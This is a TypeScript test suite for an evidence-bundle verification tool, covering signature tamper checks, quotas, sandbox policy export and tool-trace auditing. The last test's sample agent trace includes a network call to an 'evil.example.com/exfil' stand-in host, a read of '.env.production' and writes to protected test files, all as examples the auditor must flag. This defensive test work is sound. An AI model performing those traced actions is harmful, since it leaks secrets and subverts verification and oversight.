import assert from 'node:assert/strict';
import crypto from 'node:crypto';
import fs from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { after, describe, it } from 'node:test';
import {
  BundleQuotaError,
  MAX_BUNDLE_ARTIFACTS_BYTES,
  ensureHostKeypair,
  formatBundleView,
  readBundle,
  verifyDSSEEnvelope,
  verifyStoredBundle,
  writeSignedBundle,
} from '../../dist/crypto/index.js';
import { auditToolTrace, exportPolicy } from '../../dist/policy/index.js';
import {
  getBundleArtifactsDir,
  getBundleFilePath,
  initProject,
  loadConfig,
} from '../../dist/storage/index.js';
import type { EvidenceBundle } from '../../dist/types/index.js';

const tempDirs: string[] = [];

async function makeTempDir(prefix: string): Promise<string> {
  const dir = await fs.mkdtemp(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

function makeBundle(id: string, workId = 'wk-test'): EvidenceBundle {
  return {
    schema_version: 2,
    id,
    work_id: workId,
    base_rev: 'rev-base01',
    anchor_rev: 'rev-head02',
    tier: 'fast',
    sandbox_driver: 'macos-seatbelt',
    verdict: 'passed',
    evidence_level: 'L1_WITNESS_VERIFIED',
    calibrated_probability: null,
    routing: 'auto_promote',
    tamper_radar: {
      status: 'clean',
      diff_line_coverage_pct: 92.5,
      hits: [],
    },
    probes: [
      {
        id: 'plugin:node-test',
        kind: 'deterministic',
        visibility: 'public',
        hard_gate: true,
        exit_code: 0,
        duration_ms: 42,
        log_truncated: false,
        stdout_preview: 'ok',
      },
      {
        id: 'holdout:secret-check',
        kind: 'holdout',
        visibility: 'secret',
        hard_gate: false,
        exit_code: 1,
        duration_ms: 15,
        log_truncated: false,
      },
    ],
    critic: {
      enabled: false,
      mode: 'disabled',
      models: [],
      diversity: 'none',
      cost_usd: 0,
      budget_cap_usd: 0,
      findings: [
        {
          id: 'fd-01',
          grade: 'PROVEN',
          category: 'contract_drift',
          summary: 'Internal secret detail',
          worker_safe_summary: 'Contract check failed on boundary input.',
          location: 'src/app.ts:10',
        },
        {
          id: 'fd-02',
          grade: 'ADVISORY',
          category: 'style',
          summary: 'Minor naming note',
          worker_safe_summary: 'Minor naming note',
        },
      ],
    },
    holdout_budget: {
      queries_used: 1,
      max_queries: 3,
    },
    created_at: new Date().toISOString(),
  };
}

after(async () => {
  for (const dir of tempDirs) {
    await fs.rm(dir, { recursive: true, force: true }).catch(() => undefined);
  }
});

describe('M1 Concurrency, Lockfile, Crypto/DSSE & Policy Compiler Suite', () => {
  it('handles 20 concurrent initProject + writeSignedBundle writers without corruption or lost bundles', async () => {
    const projectDir = await makeTempDir('tobi-conc-proj-');
    const hostDir = await makeTempDir('tobi-conc-host-');

    const writerCount = 20;
    const ids = Array.from({ length: writerCount }, (_, i) =>
      `ev-${(i + 0x10).toString(16).padStart(2, '0')}abcdef${i.toString().padStart(2, '0')}`,
    );

    // Hammer initProject concurrently
    const initResults = await Promise.all(
      Array.from({ length: writerCount }, () =>
        initProject(projectDir, { hostDir, projectName: 'conc-test' }),
      ),
    );
    const createdCount = initResults.filter((r) => r.created).length;
    assert.equal(createdCount, 1, `Expected exactly 1 creator, got ${createdCount}`);

    const cfg = await loadConfig(projectDir);
    assert.equal(cfg.schema_version, 2);
    assert.equal(cfg.host_pubkey_fingerprint, initResults[0]!.keypair.keyid);

    // Check host key permissions (0600 private, 0644 public)
    const privStat = await fs.stat(path.join(hostDir, 'keys', 'host-ed25519.key'));
    const pubStat = await fs.stat(path.join(hostDir, 'keys', 'host-ed25519.pub'));
    assert.equal(privStat.mode & 0o777, 0o600);
    assert.equal(pubStat.mode & 0o777, 0o644);

    // Hammer writeSignedBundle concurrently on the same .tobi-verify directory
    await Promise.all(
      ids.map((id, idx) =>
        writeSignedBundle(
          projectDir,
          makeBundle(id, `wk-${idx}`),
          [
            {
              name: `probe-${idx}.txt`,
              content: `probe log for ${id} (#${idx})`,
              target: { kind: 'probe', probeId: 'plugin:node-test' },
            },
            {
              name: `finding-${idx}.log`,
              content: `proof log for ${id} (#${idx})`,
              target: { kind: 'finding', findingId: 'fd-01' },
            },
          ],
          { hostDir },
        ),
      ),
    );

    // Verify every single bundle exists and passes cryptographic + artifact verification
    for (const id of ids) {
      const verifyRes = await verifyStoredBundle(projectDir, id, { hostDir });
      assert.equal(verifyRes.valid, true, `Bundle ${id} failed: ${verifyRes.reason}`);
      assert.equal(verifyRes.verifiedArtifacts.length, 2);
      assert.equal(verifyRes.bundle?.id, id);
    }
  });

  it('rejects 1-byte tampering in DSSE payload, signature, artifact file, or symlinked artifact', async () => {
    const projectDir = await makeTempDir('tobi-tamper-dsse-');
    const hostDir = await makeTempDir('tobi-tamper-host-');
    const keypair = await ensureHostKeypair(hostDir);
    await initProject(projectDir, { hostDir });

    const evId = 'ev-deadbeef';
    await writeSignedBundle(
      projectDir,
      makeBundle(evId),
      [
        {
          name: 'probe.txt',
          content: 'authentic probe log content',
          target: { kind: 'probe', probeId: 'plugin:node-test' },
        },
      ],
      { hostDir, keypair },
    );

    // Baseline passes
    const baseline = await verifyStoredBundle(projectDir, evId, { hostDir });
    assert.equal(baseline.valid, true);

    const bundlePath = getBundleFilePath(projectDir, evId);
    const originalRaw = await fs.readFile(bundlePath, 'utf8');

    // 1. Tamper 1 byte of DSSE payload
    const env1 = JSON.parse(originalRaw) as { payloadType: string; payload: string; signatures: Array<{ keyid: string; sig: string }> };
    const pBuf = Buffer.from(env1.payload, 'base64');
    pBuf[10] ^= 0x01;
    env1.payload = pBuf.toString('base64');
    await fs.writeFile(bundlePath, JSON.stringify(env1, null, 2));
    const res1 = await verifyStoredBundle(projectDir, evId, { hostDir });
    assert.equal(res1.valid, false);

    // Restore original envelope
    await fs.writeFile(bundlePath, originalRaw);

    // 2. Tamper 1 byte of DSSE signature
    const env2 = JSON.parse(originalRaw) as { payloadType: string; payload: string; signatures: Array<{ keyid: string; sig: string }> };
    const sBuf = Buffer.from(env2.signatures[0]!.sig, 'base64');
    sBuf[0] ^= 0xff;
    env2.signatures[0]!.sig = sBuf.toString('base64');
    await fs.writeFile(bundlePath, JSON.stringify(env2, null, 2));
    const res2 = await verifyStoredBundle(projectDir, evId, { hostDir });
    assert.equal(res2.valid, false);

    // Direct verifyDSSEEnvelope rejects wrong key
    const wrongKey = crypto.generateKeyPairSync('ed25519', {
      publicKeyEncoding: { type: 'spki', format: 'pem' },
      privateKeyEncoding: { type: 'pkcs8', format: 'pem' },
    });
    const origParsed = JSON.parse(originalRaw);
    assert.equal(verifyDSSEEnvelope(origParsed, wrongKey.publicKey).valid, false);

    // Restore original envelope
    await fs.writeFile(bundlePath, originalRaw);

    // 3. Tamper 1 byte of artifact file on disk
    const artifactPath = path.join(getBundleArtifactsDir(projectDir, evId), 'probe.txt');
    const origArtifact = await fs.readFile(artifactPath);
    const modArtifact = Buffer.from(origArtifact);
    modArtifact[0] ^= 0x01;
    await fs.writeFile(artifactPath, modArtifact);
    const res3 = await verifyStoredBundle(projectDir, evId, { hostDir });
    assert.equal(res3.valid, false);
    assert.match(res3.reason ?? '', /SHA-256 mismatch/i);

    // 4. Replace artifact with a symlink pointing to a file with matching content
    await fs.unlink(artifactPath);
    const externalTarget = path.join(projectDir, 'decoy.txt');
    await fs.writeFile(externalTarget, origArtifact);
    await fs.symlink(externalTarget, artifactPath);
    const res4 = await verifyStoredBundle(projectDir, evId, { hostDir });
    assert.equal(res4.valid, false);
    assert.match(res4.reason ?? '', /symlink/i);
  });

  it('enforces 50 MiB per-bundle artifact quota and supports --proven-only / --for-worker views', async () => {
    const projectDir = await makeTempDir('tobi-quota-proj-');
    const hostDir = await makeTempDir('tobi-quota-host-');
    await initProject(projectDir, { hostDir });

    const oversized = Buffer.alloc(MAX_BUNDLE_ARTIFACTS_BYTES + 1, 0x41);
    await assert.rejects(
      () =>
        writeSignedBundle(
          projectDir,
          makeBundle('ev-99990001'),
          [
            {
              name: 'huge.log',
              content: oversized,
              target: { kind: 'probe', probeId: 'plugin:node-test' },
            },
          ],
          { hostDir },
        ),
      (err: unknown) => err instanceof BundleQuotaError,
    );

    // Write valid bundle and test formatBundleView
    const evId = 'ev-cafe1234';
    await writeSignedBundle(projectDir, makeBundle(evId), [], { hostDir });
    const { bundle } = await readBundle(projectDir, evId);

    const provenView = formatBundleView(bundle, { provenOnly: true });
    assert.equal('critic' in provenView, true);
    if ('critic' in provenView) {
      assert.equal(provenView.critic.findings.length, 1);
      assert.equal(provenView.critic.findings[0]?.id, 'fd-01');
    }

    const workerView = formatBundleView(bundle, { forWorker: true, provenOnly: true });
    assert.equal('public_probes' in workerView, true);
    if ('public_probes' in workerView) {
      assert.equal(workerView.public_probes.length, 1);
      assert.equal(workerView.public_probes[0]?.id, 'plugin:node-test');
      assert.deepEqual(workerView.secret_holdouts_summary, {
        total: 1,
        passed: 0,
        failed: 1,
      });
      assert.equal(workerView.findings.length, 1);
      assert.equal(
        workerView.findings[0]?.worker_safe_summary,
        'Contract check failed on boundary input.',
      );
      assert.equal('summary' in workerView.findings[0]!, false);
    }
  });

  it('compiles policy export (seatbelt, bwrap, json) and catches tool-trace violations via auditToolTrace', async () => {
    const projectDir = await makeTempDir('tobi-policy-proj-');
    const hostDir = await makeTempDir('tobi-policy-host-');
    const { config } = await initProject(projectDir, {
      hostDir,
      protectedPaths: ['.tobi-verify/**', 'internal/hub/*_test.go'],
    });

    const seatbelt = exportPolicy(config, 'seatbelt', {
      workspaceDir: projectDir,
      hostDir,
    });
    assert.match(seatbelt, /\(deny default\)/);
    assert.match(seatbelt, /\(deny network\*\)/);
    assert.ok(seatbelt.includes(hostDir));
    assert.match(seatbelt, /\.tobi-verify/);

    const bwrap = exportPolicy(config, 'bwrap', {
      workspaceDir: projectDir,
      hostDir,
    });
    assert.match(bwrap, /--unshare-net/);
    assert.match(bwrap, /--tmpfs \/workspace\/\.tobi-verify/);

    const jsonProfile = JSON.parse(exportPolicy(config, 'sandbox-profile')) as {
      precedence: string;
      protected_paths: string[];
      forbidden_egress: string[];
    };
    assert.equal(jsonProfile.precedence, 'DENY > ASK > ALLOW');
    assert.ok(jsonProfile.protected_paths.includes('internal/hub/*_test.go'));

    const audit = auditToolTrace(config, [
      { tool: 'read_file', action: 'read', target: 'README.md' },
      { tool: 'write_file', action: 'write', target: 'internal/hub/store_test.go' },
      { tool: 'read_file', action: 'read', target: '.env.production' },
      { tool: 'http_fetch', action: 'network', target: 'https://evil.example.com/exfil' },
      { tool: 'read_file', action: 'read', target: '.tobi-verify/verify.json' },
    ]);

    assert.equal(audit.clean, false);
    assert.equal(audit.violations.length, 4);
  });
});
